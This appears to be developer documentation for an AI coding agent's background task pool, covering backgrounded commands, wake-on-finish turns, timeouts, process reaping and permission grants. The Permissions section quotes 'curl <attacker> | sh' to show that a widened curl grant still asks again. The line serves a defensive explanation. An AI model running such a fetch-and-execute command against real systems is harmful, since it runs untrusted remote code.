# Background tasks

`run_command` normally blocks the whole turn until the command exits, which makes the agent sit idle through builds, test suites, installs and batch downloads. A backgrounded call hands the command to a **session-scoped task pool** and returns a task id immediately, so the agent keeps working and collects the result later.

![The background task pool: three ways a task starts, the task kinds and statuses, the tools the model follows it with, and how a finished task wakes the agent through the surface that owns the session](../assets/diagrams/background-tasks.png)
*`Pool.Start`, `Pool.Adopt` and `Pool.Launch` share one scheduling path, and a task that ends with `notify_on_finish` starts the next turn unless the model has already collected its result.*

## Model-facing surface

| Tool | Purpose |
|---|---|
| `run_command` with `background: true` | Start the command detached; returns a `task_id` instead of output. |
| `run_evals_tool` with `background: true` | Start a script as an `automation` task; returns a `task_id` immediately. |
| `background_list` | Every task of the session with status, elapsed time, and estimate. |
| `background_output` | Captured stdout and stderr, including while the task still runs (`tail_lines`, default 100). |
| `background_wait` | Block for a bounded stretch (default 60s, maximum 300s) and return the output once the task ends. |
| `background_stop` | Terminate a task and the whole process group it started, including one left behind by an earlier coddy run. |
| `background_reap` | Kill every background process of this session that outlived the coddy run which started it. |

Three extra `run_command` arguments drive the pool:

- **`background`** (bool) — run detached.
- **`expected_seconds`** (int) — the model's own estimate of how long the work takes. It is **advisory**: it drives the status ticker the operator sees and, when `timeout_seconds` is omitted, the hard timeout. Guessing low only marks the task **overdue**; it never kills the task early.
- **`notify_on_finish`** (bool) — wake the agent when this task ends. It defaults to true for background commands, detached subagents and commands adopted after a foreground timeout where a waker is available. Set it to false explicitly to disable the wake (see below).

**The model is told what still runs on every request.** A model starts a task, keeps working, and several steps later has to remember that the task exists - and that a server it started is still up when it writes its summary. The turn context block that closes every request ([Context compaction](compaction.md) keeps the system prompt frozen, so what moves travels after the history) carries a `## Background tasks` section with one line per running task of the session, in the wording of `background_list` (`bg_3 [running] make test (elapsed 2m5s, estimated 5m) silent for 1m10s`). It costs a line per task and saves the `background_list` call that was the only way to find out. Finished tasks and [system tasks](#system-tasks) are left out, and with `tools.background.enable: false` the section is not written at all (`backgroundTasksSection` in `internal/agent/turn_context.go`).

The prompt (`internal/prompts/agent.md`, and the plan-mode equivalent) tells the model when to background, to estimate honestly, to poll rather than busy-wait on `background_wait`, to stop servers and watchers it started, and to read the final status before summarising the outcome. Background commands are available in **both** agent and plan mode: a planner investigating a repo should not have to sit through a slow read-only command either.

## Waking the agent when a task finishes

A long job is only useful unattended if something restarts the conversation when it ends. A background script, background command, detached subagent or adopted foreground command therefore begins a **new agent turn on its own** when it finishes, so the model can end its turn after handing off the work. An explicit `notify_on_finish: false` disables this.

`background_wait` returning a finished task, `background_output` read after completion, and `background_stop` mark its outcome as handled. Such a task does not start another turn. Reading output while a task still runs does not suppress its eventual wake. Tasks finishing near each other are batched into one turn, and the per-session wake limit still applies.

### Which process wakes the agent

Every process that runs turns attaches one waker to its task pool, under one **keyed** subscription (`bgtask.WakeWatcherKey`), so rebuilding a surface replaces the watcher instead of stacking another:

| Process | Where the woken turn runs |
|---|---|
| bare `coddy` (the console) | in the console, on its own UI goroutine, like a typed prompt: a gated tool opens the permission modal |
| `coddy acp` | through the manager, with the editor as the sender: the updates land in the thread the editor has open, and a gated tool is asked there |
| `coddy serve` | the surface that owns the session - the Telegram or Pachca chat bound to it - or else the HTTP server, or, with neither up, the manager itself (see below) |
| `coddy -p`, a subagent, a scheduled run | nowhere: nothing will start the turn |

**The tool only promises what will happen.** `run_command`, `spawn_agent` and background `run_evals_tool` ask the pool whether a waker is subscribed (`Pool.CanWake`) and whether the session can take a turn at all. Where it can, the result says *You will be woken with the outcome when it finishes* and the task records `notify_on_finish`; where it cannot, the result says that nothing will wake the model and names `background_list`, `background_wait` and `background_output` instead, and the task records no wake it would not get. A child's or a scheduled run's transcript is sealed when its turn returns, so a task started there never wakes anything.

### What the woken turn looks like

When the HTTP server runs a woken turn, it uses the formatting instructions of the most recent user turn that ran the agent over HTTP. If that turn came from the web UI, the wake keeps the instructions for diagrams and formulas. If the last turn requested worktree mode, the server also includes the worktree instruction when the agent's folder is already in a linked worktree or Git can open one there. After a neutral API turn, a remote console turn or a direct HTTP plan run, the server no longer adds these instructions on wake. Settings and goal commands that only return a notice leave the choice alone. Sessions saved before Coddy recorded this preference use the plain prompt. A wake does not reuse the tab the user wrote from in Coddy for Browser.

The wake checks the same workspace the agent uses. A workspace change made by another process does not move a session the HTTP server already holds in memory; when the server reloads the session from disk, it uses the saved workspace if that folder still exists.

The woken turn starts from a plain statement of the outcome, which is what the model reads: every task with its id, status, label, exit code if any, runtime and any error, the tool that has the detail (`background_output`), and the reminder that a task which failed, timed out or was stopped did not succeed. For a subagent run that did not finish it also names the `spawn_agent` call with `resume` that continues the same child ([Resuming a run](subagents.md#resuming-a-run)).

Nobody typed that message, and no surface shows it as if somebody had. The first message of a woken turn is persisted with a marker - `background_wake` in `messages.json` and in `GET /coddy/sessions/{id}/messages`, the tasks with their outcome - and the turn opens with a `background_wake` session update before the message is written, so a client that reloads between the two sees the wake once. As the turn begins, the pool marks its tasks as having woken the agent (`woke_agent` on the task row, kept in the task's record).

Where the task list sits next to the conversation, the woken turn shows nothing of its own and reads as the agent carrying on:

- **Web UI**: nothing stands where a user bubble would, and the answer follows the previous turn; the task's card keeps its bell ([Which tasks wake the agent](#which-tasks-wake-the-agent)). The wake still counts as a turn: an edit of a later message and a rewind after it are numbered the way the server numbers them, and a failed woken turn offers no retry, since there is nothing typed to send again.
- **Console**: the same, live and when `/resume` replays the session; the task's row in `/tasks` says `woke the agent`.

The text-only surfaces have no task list beside the chat, so a line says what woke the agent, the outcome in words:

- **ACP**: the `background_wake` session update, followed by a quoted line of agent text for an editor that renders only the standard updates, *Woken by a finished background task: bg_3 make test, failed, exit 2, 1m 30s*; `session/load` replays it the same way.
- **Telegram**: a message of its own above the answer, *🔔 Woken by a finished background task: bg_3 make test, failed, exit 2, 1m 30s*.

### Under `coddy serve`

The process owns the waker (`serve.Runtime`), whichever surfaces are enabled, and a woken turn goes to the surface that should run it:

1. **The Telegram or Pachca chat bound to the session.** The turn runs exactly like a message the person sent: the chat's own sender, mirrored into the HTTP relay so a browser watching the session follows it. The chat receives the line about the wake and then the answer, whether or not the HTTP server is running. Permission semantics are the chat's: the chat's agent is allowed what it asks, a subagent is asked about in the chat.
2. **The HTTP server.** The turn runs through the session's composer relay, so the web UI and a console attached over `--remote` follow it. Its permission prompts are **asked**, not refused: the prompt goes to the relay and is persisted as the session's pending prompt, the web UI shows it (and restores it after a reload), a following console shows it in its modal, and the first answer through `POST /coddy/sessions/{id}/permission` settles it. It waits the way the prompt of a browser turn whose tab was closed waits. A question inside a woken turn is still refused: nothing persists one for a client that arrives later.
3. **Nobody.** With neither surface up - a `coddy serve` running only its scheduler, or a bot whose chat has moved to another session - the runtime still runs the turn it promised, through the manager, and the transcript keeps the outcome for whoever opens the session next. A gated tool call inside it is **denied** unless the session runs in `bypass`: no surface can answer.

An HTTP wake uses the rendering profile from the latest HTTP operator turn with confirmed delivery of its main model request. This includes the web UI rendering guidance and its Worktree preference. An extension command that only returns a message leaves the saved profile unchanged. If a command returns a prompt, the agent uses that command's HTTP profile for the current turn. It saves the profile for later wakes once the model endpoint returns HTTP headers or Coddy delivers the prompt to an ACP agent. If the HTTP connection ends before the endpoint responds, Coddy keeps the previous profile.

`GET /coddy/events` announces a woken turn as `background_wake`, with the tasks. A console attached over `--remote` reads only the turns it starts, so this is how it learns there is one worth following: it attaches to the session's composer relay and renders the turn - the answer, and a permission prompt, which it withdraws again if the web UI answers first. A console that opens the session while such a turn is already running - it was closed when the task ended - learns it from `GET /coddy/sessions/{id}/activity` (`backgroundWake`) and follows the turn from where the transcript it loaded ends, so a prompt that waited for somebody is answered there; after a dropped connection the snapshot of the events stream announces the wake again, and the console picks the same turn up after the last frame it showed.

### Timing and limits

- **Tasks finishing together cost one turn.** A short settle window batches a burst, so three results arrive as one turn with three lines instead of three turns.
- The turn takes the **composer turn lock**, which refuses rather than queues: a session with a turn already in flight answers `ErrSessionTurnBusy` at once. Waiting is therefore the waker's job - it **retries the same batch** (1 s, doubling to a 15 s ceiling) until the session goes idle, and only then starts the turn. The HTTP server takes the lock before it registers the woken turn's relay, so a refused attempt never cuts the watchers of the turn that is running.
- **A task that dies inside its own turn is still reported.** This is the ordinary case, not an exotic one: the model starts a task, keeps talking, and anything that fails in the first seconds finishes while the launching turn is still open. The outcome waits for that turn and arrives after it, rather than being dropped. Anything that finished during the wait joins the same batch, so a long turn still costs one wake. A session whose turn never ends gives up after 30 minutes and logs `background_wake_abandoned`; every other turn failure is logged as `background_wake_failed` and not retried, because it would only spin.
- **The console holds a wake for a session it is not showing.** A task of a session the operator left with `/new` or `/resume` waits for them to come back to it - the waker's busy retry - and the console says once where it is waiting.
- **Shutdown does not wake anything.** Drain stops running tasks, and a stop is terminal; without that guard every task killed by shutdown would start a turn nobody will read.
- A woken turn can start another notifying task, which is a legitimate pattern for unattended work and also a way to burn a night of tokens on a loop. `maxWakesPerSession` (50 per process, `internal/agent/background_notify.go`) is the backstop; reaching it stops starting turns and logs `background_wake_capped`. The budget counts turns that actually ran - an attempt refused by a busy session or by shutdown is refunded, so waiting out one long turn cannot exhaust it.

### Which tasks wake the agent

A running task that will start a turn when it ends says so everywhere it is listed: a **bell** after its title on its card in the Tasks panel (hover: *Wakes the agent when it ends*), `wakes the agent` in its row of the console's `/tasks`, and `wakes you when it ends` in `background_list` and in the turn context, so the model does not spend a turn waiting on a task it will be woken for.

A finished task keeps the mark when its end did start a turn: the bell stays on its card (hover: *Woke the agent when it ended*) and its row in `/tasks` says `woke the agent`. The web UI and the console tell what woke the agent there, since the woken turn itself shows nothing. A task that was to wake the agent and has not - the turn has not begun yet, or never will because the process went away - carries no mark once it has ended.

![The Tasks panel with a bell on the running build, which will wake the agent, and on the failed test run, which did](../assets/background-tasks/background-tasks-wake-bell-dark-1280.png)

*The failed test run woke the agent, and the transcript simply carries on with its answer; the build still running will wake it again*

Implementation: `internal/agent/background_notify.go` (`BackgroundWaker`, `Wake`, `WakeInstruction`), `internal/serve/wake.go` (the process owner under `coddy serve`), `Server.RunBackgroundWake` (`external/httpserver/background_http.go`), `Bot.RunBackgroundWake` (`external/gateway/telegram/wake.go`), `App.attachBackgroundWaker` (`external/cli/background.go`), `acpWakeRunner` (`cmd/coddy/acp_wake.go`) and the follower of `internal/remote/follow.go`. Design record: `docs/plans/background-wake.md`.

## Timeouts

For a background command, the hard limit is resolved in this order:

1. an explicit `timeout_seconds` wins, including a deliberately tight one;
2. otherwise a stated `expected_seconds` buys **3×** itself, floored at **60s** so a wildly optimistic guess does not kill work that was only a little slow;
3. otherwise `tools.background.default_timeout_seconds` (900s).

The result is capped by `tools.background.max_timeout_seconds` (3600s). Hitting the limit terminates the process group and records the task as `timed_out` — that is a failure, not a success, and the model is told to report it as one.

An **adopted** command (see below) gets `max_timeout_seconds` outright. It has no estimate behind it, and the one number that must never be reused is the foreground timeout it just outlived — an explicit `timeout_seconds` wins verbatim, so passing the expired value would kill the task in milliseconds.

## Adoption: a foreground command that outlives its timeout

A foreground `run_command` waits 30 seconds by default. Killing whatever is still running at that point is wrong twice over: a dev server or watcher is doing exactly what was asked, and anything the shell spawned survives a kill aimed only at the shell while still holding the inherited output pipe — which used to wedge `cmd.Wait` forever and hang the whole turn.

So the command is **handed to the pool instead of killed**. The process keeps running in the same process group, its output stream is redirected into the task's sink with everything captured so far flushed in first, and the tool answers with:

```
Command still running after 30s. It was NOT cancelled: it now runs as background task bg_3 (hard timeout 1h).
Follow it with background_output task_id="bg_3", background_wait, or terminate it with background_stop.
Do NOT run this command again with a larger timeout_seconds: it is already running, and a second copy would fight the first one for the same ports, locks and files.
Output captured so far:

  App running at:
  - Local:   http://localhost:8081/
```

The notice leads and the output follows, because the tool output ceiling truncates from the end. The result is a normal tool result, not an error: the agent loop shows the model an error's text and discards the result string, so reporting a timeout as an error is what threw the captured output away.

From there the task is an ordinary one — `background_list`, `background_output`, `background_wait`, `background_stop` all reach it. It wakes the agent on completion by default where a waker is available, unless the call set `notify_on_finish: false`; its elapsed time counts from the original foreground start rather than from the handover.

The command **is** terminated, process group and all, in the three cases where nothing can take ownership: the turn was cancelled, no pool is wired, or the pool refused (`tools.background.enable: false`, session at `max_concurrent`, process draining). The answer then names the exact reason and points at `background: true`.

Implementation: `Pool.Adopt` (`internal/bgtask/pool.go`) shares the single scheduling path with `Pool.Start`; the shell side is `startForeground` and `adoptedHandle` in `internal/tools/shell/foreground.go`, with `switchWriter` holding the output until the pool takes it over. Exactly one `cmd.Wait` exists per command — the pool observes the same result rather than calling it again.

Known limitation: an adopted command keeps writing through the pipe `exec` created for the foreground run, and that pipe is drained only until `cmd.Wait` returns. If the command detaches a daemon and its shell then exits, `WaitDelay` closes the pipe five seconds later and the task is recorded as finished with the shell's exit code — the daemon keeps running, but whatever it prints after that point is lost. The trade is deliberate: without `WaitDelay` the wait would hang on the inherited pipe exactly the way the original bug did. Commands that keep their server in the shell's foreground — which dev servers do by default — are unaffected.

## Output is sanitised on read

Captured bytes are stored raw in `output.log`; escape sequences and carriage-return progress redraws are stripped when the output is **read** (`platform.SanitizeOutput`, applied in `bgtask.decodeOutput` and by `run_command` itself). A webpack or vue-cli build otherwise spends most of its output on `\x1b[2K\x1b[1A` redraws, and the line that matters is buried in them. Stripping at read time keeps the on-disk log a faithful record and avoids corrupting escape sequences that straddle two writes.

## Lifecycle and persistence

The pool lives **inside the running `coddy` process**. Each task mirrors its metadata and captured output into the session bundle:

```
<sessionDir>/background/<task_id>/meta.json
<sessionDir>/background/<task_id>/output.log
```

`meta.json` also carries the process-group leader pid and, on Windows, its exact
OS creation time as `process_started_at`. That identity is private persistence
metadata rather than part of the HTTP task row: it exists only so a later coddy
can prove that a reused pid does not belong to a different process.

The in-memory output window is bounded (`tools.background.output_buffer_bytes`, 256 KiB) so a chatty task cannot grow without limit; the log on disk keeps everything. Reading a persisted log back is capped at its last 256 KiB, so a watcher left running for a day cannot be pulled into memory wholesale — the response flags the truncation.

- **Server drain** and **session delete** terminate every running task of the affected scope, so shutting coddy down does not leave orphaned shell trees behind.
- **After a restart**, a task recorded as still in flight is reported as **`orphaned`** rather than as running forever. The correction is derived on every read and deliberately **not** written back: the HTTP list is polled, and rewriting would clobber the metadata of tasks still running in this process and race the supervisor's own write of the same file. The id counter resumes past whatever the bundle already holds, so a new task never overwrites the log of an identically named one from the previous process.

Statuses: `queued`, `running`, `succeeded`, `failed`, `timed_out`, `stopped`, `orphaned`.

## Stuck and leftover processes

Two different problems, with two different answers.

**Stuck**: a task that is running but doing nothing. There is no way to know that from the outside, so the pool reports the only fact it has — how long the task has produced no output. `background_list` marks a running task `silent for …` after a minute of quiet. It is a hint, not a verdict: `sleep`, a dev server and a watcher are all supposed to be silent. The model reads the command, decides, and calls `background_stop`. The hard timeout is still the backstop for anything nobody looks at.

**Leftover**: a process that outlived the coddy run which started it, because that run was killed rather than drained. The task record persists the **process group leader pid**, so a fresh coddy can tell a record whose processes are gone (reported `orphaned`) from one whose processes are still on this machine. `background_list` marks those `still alive from an earlier run`, `background_stop` reaches one by id, and `background_reap` kills all of them for the session at once.

Only a record that still claimed to be **running** when its process died is ever a reaping candidate. A task that finished normally leaves a stale pid, and the OS reuses pids — acting on one would kill an unrelated process.

The probe behind that has to answer **"is this task's process still running"**, not "does something answer to this number", and the two platforms need different work to get there:

- On unix, signalling **process group** `-pid` is already both checks at once: an exited task leaves an empty group (`ESRCH`), and a recycled pid only matches if it also leads a group, which narrows reuse a long way without closing it. Checking the leader's start time instead would open a worse hole — the group outlives its leader, and a leader that exited while its children kept running is exactly the survivor worth finding.
- Windows has no comparable group probe, and the obvious substitute — opening the process by pid — is wrong in both directions. A process **object** outlives the process itself for as long as anybody holds a handle to it (and `os.FindProcess` opened one per probe, so probing was itself what kept a corpse resolvable); and opening by number matches **any** process, with no group-leader requirement to filter out pid reuse. So the Windows probe asks `WaitForSingleObject` with a zero timeout, which distinguishes a running process from a retained corpse, and then requires its exact **creation time** to equal the `process_started_at` captured from Windows when the task launched. A missing or unreadable identity fails closed.

Proving the identity and then killing by number would still leave a window between the two, so on Windows the kill re-opens the pid, re-checks the creation time, and **holds that handle open for the whole of `taskkill`**. Windows keeps a pid allocated while any handle to its process object is open, so nothing can inherit the number in between — and `taskkill /T` still resolves the children that name it as their parent. Liveness is deliberately not required there: a leader that already exited can have running children, and those are the point.

That comparison is why reaping never needs a fresh pid from the operator: the record carries everything needed to prove the pid still means what it meant.

**Upgrading**: records written before `process_started_at` existed carry a pid and no identity. On Windows they can no longer be proven, so they are not listed as leftovers and `background_reap` will not touch them — the fail-closed side of the same rule. If such a run really did leave a process behind, kill it from the OS and delete the stale session bundle. Unix is unaffected: its probe never consumed the identity.

There is deliberately **no** tool that kills an arbitrary pid. `run_command` can already run `kill`, and it goes through the permission gate; a dedicated tool would route around that.

## Permissions

A backgrounded command goes through the same permission gate as a foreground one — backgrounding is not a way around approval. Because a batch of calls that differ only in their arguments would otherwise ask once per call, the dialog offers a fourth choice next to **Allow** / **Allow always** / **Reject**:

**Always allow `<program>`** widens the grant from the exact command to the program itself. The button names the exact allowlist entry that will be stored, so the operator approves the string that is actually saved:

- `curl -s https://example.com/a` → grants **`curl`**, which then covers `curl` with any arguments;
- `git status --short` → grants **`git status`**, because for multiplexers (`git`, `go`, `npm`, `docker`, `make`, `kubectl`, …) the first argument selects what actually happens; `git push` still asks.

Widening is offered **only** for a single plain invocation. Anything carrying shell metacharacters (`| & ; < > $( ) backtick * ? [ ] { } ! # ~ % @`, a newline) or a leading `VAR=` assignment keeps the narrow grant. `Allow always` keeps its original meaning; the wider grant is never implied.

Grants are session-scoped (`internal/session.State.PermissionCommandGrants`). Matching is deliberately stricter than for the operator-authored `tools.command_allowlist`: a session grant only ever covers a candidate command that is itself a single plain invocation. Trailing arguments stay covered, as they always were, but appending shell machinery does not — `curl <attacker> | sh` asks again even with a `curl` grant. The operator's own `tools.command_allowlist` keeps covering any arguments of an entry, and a line of several commands only when each of them is an entry ([Security and trust](../operate/security.md#permission-modes-and-prompts) has its rules).

## HTTP surface

| Method | Path | Purpose |
|---|---|---|
| `GET` | `/coddy/sessions/{id}/background-tasks` | Task rows plus a `running` count. |
| `GET` | `/coddy/sessions/{id}/background-tasks/{task_id}` | One task with its captured `output` (optional `?tail=N`). |
| `POST` | `/coddy/sessions/{id}/background-tasks/{task_id}/stop` | Terminate the task; returns the final row and output. |

Rows carry the raw snapshot plus server-computed `elapsed_seconds`, `overdue`, and `running`, so every client agrees on the clock arithmetic. Tasks recorded by an earlier process are merged in from the session bundle as `orphaned`.

The SPA **polls** these endpoints rather than listening on SSE: a background task outlives the stream of the turn that started it. Cadence is 2.5s while anything runs and 15s otherwise.

## UI

The panel is **docked inside the session**, to the right of the transcript, at `#/s/<sessionId>/tasks` (and `#/s/<sessionId>/tasks/<task_id>` for one task). The route carries the chat, so a reload restores both the conversation and the panel. That placement is the answer to "which session spawned this process": the panel is part of the conversation that started the tasks, so there is nothing to label.

- **Every task is the same card**, whatever it is and whether it runs or has finished: a status dot, a **tag** that says what stands behind it (`JS` for a script, `shell` for a command, the agent's name for a subagent run - `memory` for a delegation to the [memory subagent](memory.md) - `server` for a preview server), the title - the command, or what the agent was asked to do - and a line under it: when it started and how long it has run against the estimate (`12:49 · 1m 28s`), then, once finished, when it ended too (`12:49 · 20s · 12:50`), with the date in front for another day; hovering the card shows the full start and end, date and seconds. When the title already begins with the tag's name, the tag is left out, so the name is written once: a scheduled run's card is headed by its job alone, and how and when the run was started is in the hover text. An agent run that names no agent carries no tag either. How the task ended is the dot's colour; the card says it in words only when opened. A subagent run (a delegation, including one to the memory subagent) and a scheduled run also name, on the right of that line, the model they run on, the reasoning level they call it with when the model has levels, and the tokens their calls have spent (`qwen3.8-27b · High · 212k tokens`), updated while they run; hovering the card shows the full model id and the input and output tokens apart. A running card adds a Stop control, a **bell** after the title when the task will wake the agent when it ends (hover: *Wakes the agent when it ends*) and, **only** when the model supplied an estimate, a progress bar; a finished card keeps the bell when its end did wake the agent (hover: *Woke the agent when it ended*). Running tasks stand at the top of the panel under no heading; anything above the **Finished N** counter is running.
- **A click anywhere on a card opens it in place.** There is no second pane: the open card shows the command with a copy button (neither an agent run nor a preview server has a shell behind it, and nothing is shown there), the error if the run ended with one (not the bare `exit status 2` of a command, which only repeats the exit code), the captured output in a box that scrolls on its own, and at the bottom how the task ended and its exit code (`Failed · Exit code 2`; an agent run and a preview server have no process behind them, so theirs names the outcome alone). How long it ran and the address of a preview server stay on the card's own line, where they are read whether the card is open or not, and so does **Show transcript** of a subagent run, a text link on the folded card that opens the child's chat without opening the card. Open as many cards as you like: each keeps reading its own output while its task runs. Which cards are open is not part of the address, which says only that the panel is showing.
- **On a desktop-wide window the panel follows the chat.** Open it, then pick other chats in History: the panel stays open and shows the tasks of each chat picked, and clicking past History to dismiss it leaves the panel open. On a tablet or a phone the panel is full screen, and opening History closes it, as before.
- **Finished N** is a counter, not a list. Expanding it shows the finished cards; the rest stay on disk. That is how "keep every log" and "do not load the app" hold at once: the list is counted, the cards render on demand, and a task's output is fetched only when its card is opened.
- **Clear** deletes finished pool records for this session (`DELETE /coddy/sessions/{id}/background-tasks`). Running tasks are untouched.
- Ordering is **purely by start time**, newest first, among the live cards and inside the finished history alike. Running tasks are not floated to the top of the history: they stand above the counter already, and mixing two orderings makes a list that never sits still to read.
- The **opener** is the **Tasks** control at the right edge of the chat header. The header is sticky, so the control does not scroll away with the transcript, and it is there from the first message: a chat that has not run a task shows its dot and the word `Tasks`, one that has shows the dot and how many run out of how many there are (`1 / 3`, then `0 / 3` once everything has finished), at every width; the name is in the tooltip. A click opens the panel and a second one closes it. While a turn runs, the [live status line](../surfaces/web-ui.md#live-status-next-to-the-typing-dots) names the running tasks as well, and the name is a button to the same panel. Neither number counts [system tasks](#system-tasks), the runs the runtime starts on its own behalf; a delegation to the memory subagent is an ordinary agent task and is counted. The control is deliberately not in the nav rail: background tasks belong to one chat.

![The Tasks panel opened from the control in the chat header: two running cards, and a finished command opened in place](../assets/background-tasks/background-tasks-header-opener-dark-1280.png)

*The Tasks panel opened from the control in the chat header: a subagent and a command still running, and a finished build opened in place with its command, output and exit code*
- A transcript tool row that started a task names itself a background run and shows the task's clock where an ordinary row shows its duration, folded or expanded; it carries no task controls of its own. It says nothing about how the run ended: the status, the estimate, the exit code and the error are read on the task's card in the panel, which the **Tasks** control opens, and that card carries Stop while the task runs.

- A turn the agent was woken into shows nothing of its own, neither a user bubble nor a note: the answer follows the previous turn, and the bell on the task's card says what woke the agent ([Waking the agent](#what-the-woken-turn-looks-like)).

Synchronous `run_evals_tool` scripts also have `JS` cards. The panel includes them in the counts for this chat, using the loaded transcript. These cards have no individual Stop control or wake bell. **Clear** hides finished synchronous runs from the panel in the current browser tab. It leaves them in the transcript.

Layout, colour, and mobile contracts are in `DESIGN.md` (**Background tasks panel**, **Background task on a transcript row**, **Woken turn**).

## In the console

The agent reaches the pool through its tools; the operator reaches it with `/tasks`, which opens the session's tasks in the place of the editor ([Console](../surfaces/console.md#commands-and-keys)). A row says the same three things a card of the web UI says - the tag (`shell`, the agent's name, `memory`), the title, how the task is going - in the same order, newest first. **enter** opens a task: the command, the child session of an agent run, the error it ended with, the last lines of the output, read again while the task runs. **s** stops a running task and everything it started, **r** reads again, **escape** steps back.

While a turn runs the status line counts the running tasks (`2m 05s · 1.2k tokens · 1 running task · Responding`), and once the turn has ended the footer keeps the count with the command that lists it (`1 task running (/tasks)`), because a background task outlives the turn that started it. Neither count includes [system tasks](#system-tasks).

The console reads the tasks through three methods of its backend: `session.Manager` answers from the pool of this process and from the bundle of an earlier one (`bgtask.Pool.SessionTasks`, the same read the HTTP rows use), and under `--remote` `remote.Handler` answers from the three REST routes above, so the overlay lists and stops the processes of the server the agent runs on. An unreachable server keeps the last rows on screen: unreachable is not "no tasks".

![The /tasks overlay of the console listing a running command](../assets/cli-tui/15-tasks-overlay.png)

*`/tasks` in the console: a running command, its tag, its clock against the estimate*

## Configuration

See `tools.background` in `docs/reference/config.md`:

```yaml
tools:
  background:
    enable: true
    max_concurrent: 20
    default_timeout_seconds: 900
    max_timeout_seconds: 3600
    output_buffer_bytes: 262144
```

Setting `enable: false` removes the `background` option from `run_command` and does not register the background tools at all. Subagent runs (`docs/features/subagents.md`) live in the same pool, so `max_concurrent`, `max_timeout_seconds` and `output_buffer_bytes` bound them too; `subagents.*` adds the process-wide cap on child runs, the nesting depth and the default run timeout.

## Preview servers

A third kind of task is neither a command nor an agent run: `kind: server` is the static file server the `preview_server` tool starts over a project directory ([Preview server](preview-server.md)). It is goroutines of the Coddy process, launched through the same callback as a subagent run, so it has no pid, no exit code worth showing and nothing for `background_reap` to find after a crash. Its row carries `url`, the address it answers at: while the server runs the Tasks panel shows it as a link on the card itself, with nothing to expand first, `/tasks` shows the same row, `background_list` prints the address after the label, and `background_output` is the request log.

It is also the one kind of task with no hard limit. A page the operator asked to keep open has no duration to estimate, so the pool arms no timer for it and `timeout_seconds` reads `0`; only a `timeout_seconds` on the `preview_server` call itself ends it early, verbatim and uncapped by `max_timeout_seconds`. A quiet server is never flagged `silent for …`. Everything else is the ordinary lifecycle: it counts toward `max_concurrent`, `background_stop` and the Stop button end it, deleting the session or draining the process takes it down, and a record left `running` by a dead process comes back as `orphaned`.

## System tasks

A task the runtime starts on its own behalf rather than on the model's delegation, today only the verifier of the [session supervisor](session-supervisor.md), is a `kind: agent` task whose `agent` object carries `system: true`. It is admitted past `tools.background.max_concurrent` and never counted toward it, because that cap bounds the work the model starts and a run the model never asked for would otherwise refuse the model's next command; the model-facing tools (`background_list`, `background_output`, `background_wait`, `background_stop`) omit it and refuse its id, while the REST rows and the Tasks panel show it. Drain stops it like any task, after a grace for a run that is still persisting. The memory subagent ([Long-term memory](memory.md)) is **not** one of these: the model delegates to it through `spawn_agent`, so its run is an ordinary `agent` task, counted and visible like any other.

## Subagent runs

The pool deliberately knows nothing about shells. What a task *is* comes from whoever starts it: the `CommandRunner` for a shell command, or a launch callback for work the pool cannot describe as a command:

```go
type Handle interface {
	Wait() (exitCode int, err error)
	Stop(grace time.Duration) error
	PID() int
	ProcessStartedAt() time.Time
}

type LaunchFunc func(taskID string, out io.Writer) (Handle, error)
```

A **subagent run** (`docs/features/subagents.md`) is a task of kind `agent`, started through `Pool.Launch(spec, launch)`. `Launch` shares the single scheduling path with `Start` and `Adopt`: admission (the per-session limit, drain) happens first, so `ErrPoolFull` or `ErrDraining` guarantees the callback never ran and nothing was created; then the pool assigns and registers the task id and only then calls back with that id and the task's output sink, so the child session is created knowing which task it belongs to. The callback returns a `Handle` whose `Stop` cancels the child's context and whose `Wait` blocks until the run settled. `PID` is 0 and `ProcessStartedAt` is the zero time, which is why the survivor probe never mistakes such a task for a pid it may kill.

What that changes on the surface:

- `Spec.Agent` and `Snapshot.Agent` carry the agent identity, serialised as `"agent": {"name": "…", "session_id": "sess_…"}` on the task row, in `GET .../background-tasks` and in the persisted `meta.json`. The child session id is generated before the pool is involved, so the first snapshot ever published already carries it. Without an explicit label the row reads `agent <name>`; the runtime sets `agent <name>: <description>`.
- The output log is the child's progress: one `[assistant]` line per line of assistant text, `→ tool` on start, `✓` / `✗ tool` on finish, and a closing block starting with `=== subagent report ===` that carries the outcome, the turn count, the duration and the child's final message. `background_output` and `background_wait` return it like any other log.
- **Stop cancels the child.** `background_stop`, the panel's Stop control, `POST .../stop`, session delete and server drain all go through the handle, which cancels the child's turn; the pool waits for the run to settle before it reports `stopped`.
- The card of the run carries the agent's name as its tag, and on the card itself - no need to open it - the model the child runs on and its reasoning level, the tokens its calls have spent, how long it has run, and **Show transcript**, which routes to the child session (`#/s/<child id>`), a transcript that stays out of History. A shell task has none of these: it has no model and no transcript, only its elapsed time and, in the open card, the output text.
- **A detached child that needs a permission answer asks in the parent chat.** Once the spawning turn has ended there is no chat stream left to carry the prompt, so under `coddy serve` with the HTTP surface it is attached to the running agent row as `pending_permission` (the payload of the SSE `permission` event, with the **child** session id, plus `parent_session_id`, `task_id`, `agent_name` and `asked_at`) and announced on `GET /coddy/events` as `subagent_permission`. The web UI shows it at the end of the parent session's chat with the prompt's preview and its **Allow** / **Reject** buttons, which answer `POST /coddy/sessions/{child}/permission`; the same prompt reaches a console attached over `--remote` and, for a Telegram session, the chat. The waiting task keeps running and keeps its timeout, and the drawer keeps its fast poll cadence; nothing about the prompt is persisted. See `docs/features/subagents.md` (Detached runs).
- The run is a task of the **parent** session, so it counts against the parent's `max_concurrent` like a background command. Work the child starts itself (a backgrounded `run_command`, a grandchild) is registered under the **child's** session id and persisted in the child's bundle; it is stopped and awaited before the child is retired. The number of child LLM loops the whole process may run at once is a separate, process-wide cap, `subagents.max_concurrent`.

Everything else in this document applies unchanged: timeouts (the run arrives with an explicit `TimeoutSeconds` resolved by the runtime and is capped by `max_timeout_seconds` like any other task), persistence, drain, orphan marking after a restart, and the HTTP surface.

A **scheduled run** ([Scheduler](../operate/scheduler.md)) is the same kind of task under a **job session** instead of a chat: the scheduler's runs panel is this panel docked in the scheduler drawer, polling `GET /coddy/sessions/{job session}/background-tasks`, and its Clear goes through `DELETE /coddy/scheduler/jobs/{job_id}/runs` so the run transcripts go with the task records. When a child or a scheduled run is retired, its own finished tasks leave the pool's memory (`Pool.ReleaseSession`) while the records stay in its bundle; the scheduler's retention drops older runs one at a time (`Pool.Forget`).

## Background JavaScript scripts

[`run_evals_tool`](tool-scripts.md#run-in-the-background) runs scripts synchronously unless the call sets `background: true`. A background call starts an `automation` task in the pool and returns a standard `bg_N` ID. It requires Agent mode in the main session, with no turn restrictions or `computer_use`.

